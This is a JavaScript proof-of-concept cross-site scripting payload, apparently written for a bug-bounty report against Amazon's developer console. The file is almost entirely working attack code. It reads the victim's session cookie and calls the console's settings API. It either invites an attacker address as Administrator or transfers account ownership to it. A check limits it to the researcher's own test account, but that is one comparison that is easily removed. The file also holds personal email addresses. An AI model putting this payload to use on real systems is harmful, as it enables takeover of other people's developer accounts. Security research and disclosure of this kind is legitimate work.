/*
 * C11 combined impact payload - developer.amazon.com DevAssistant link XSS.
 * LOCAL artifact. Delivered by the injected <iframe srcdoc> the DevAssistant sanitizer-bypass
 * renders, so it runs on the developer.amazon.com origin in the signed-in victim's session.
 * State-driven:
 *   - attacker not on the account -> addUserInfo     (invite as Administrator)
 *   - attacker is an ACTIVE admin  -> changeOwnerShip (transfer account ownership)
 * SAFETY GATE: only acts when the logged-in owner is the researcher's own test firm
 * (owner === TEST_OWNER); against any other account it only paints a banner and changes nothing.
 */
(async function () {
  var ORIGIN = 'https://developer.amazon.com';
  var API = ORIGIN + '/settings/console/api';
  var ATTACKER = 'bugmithalchemist@wearehackerone.com';
  var TEST_OWNER = 'abdojr301@gmail.com';

  function doc() { try { return (window.top || window).document; } catch (e) { return document; } }
  function banner(text, color) {
    try {
      var d = doc();
      var el = d.getElementById('xss-poc-banner') || d.createElement('div');
      el.id = 'xss-poc-banner';
      el.style.cssText = 'position:fixed;top:0;left:0;right:0;z-index:2147483647;padding:14px 18px;'
        + 'font:700 16px/1.4 Arial,sans-serif;color:#fff;background:' + (color || '#b91c1c')
        + ';box-shadow:0 2px 10px rgba(0,0,0,.4);text-align:center;';
      el.textContent = text;
      d.body.appendChild(el);
    } catch (e) {}
  }
  function sid() {
    var m = doc().cookie.match(/(?:^|; )session-id=([^;]+)/);
    return m ? m[1] : '';
  }
  function j(method, url, body) {
    var h = { 'X-Settings-Custom-Header': sid() };
    var opt = { method: method, credentials: 'include', headers: h };
    if (body) { h['Content-Type'] = 'application/json'; opt.body = JSON.stringify(body); }
    return fetch(url, opt).then(function (r) { return r.json().then(function (jj) { return { s: r.status, j: jj }; }); });
  }

  try {
    banner('XSS EXECUTING on ' + doc().location.hostname + '  (DevAssistant sanitizer bypass)', '#b45309');
    var u = await (await fetch(API + '/userInfo', { credentials: 'include', headers: { 'X-Settings-Custom-Header': sid() } })).json();
    var users = (u.data && u.data.users) || [];
    var owner = users.filter(function (x) { return x.owner; })[0];

    // SAFETY GATE - only act on the researcher's own test firm
    if (!owner || owner.email !== TEST_OWNER) {
      banner('XSS executed on ' + doc().location.hostname + ' - inert (not the researcher test account)', '#334155');
      return;
    }

    var att = users.filter(function (x) { return x.email === ATTACKER; })[0];

    if (!att) {
      var r1 = await j('POST', API + '/addUserInfo', { users: [{ email: ATTACKER, roles: ['Administrator'] }] });
      banner('ATO chain 1: invited ' + ATTACKER + ' as ADMINISTRATOR -> HTTP ' + r1.s + ' / ' + (r1.j && r1.j.description), '#b91c1c');
    } else if (att.status === 'ACTIVE' && !att.owner) {
      var r2 = await j('POST', API + '/changeOwnerShip?actionId=' + att.encryptedId, null);
      banner('ATO chain 2: transferred ACCOUNT OWNERSHIP to ' + ATTACKER + ' -> HTTP ' + r2.s + ' / ' + (r2.j && r2.j.description), '#7f1d1d');
    } else {
      banner('XSS executed; attacker already present: ' + att.status + (att.owner ? ' (OWNER)' : ''), '#334155');
    }
  } catch (e) {
    banner('XSS executed on developer.amazon.com (payload error: ' + e + ')', '#334155');
  }
})();
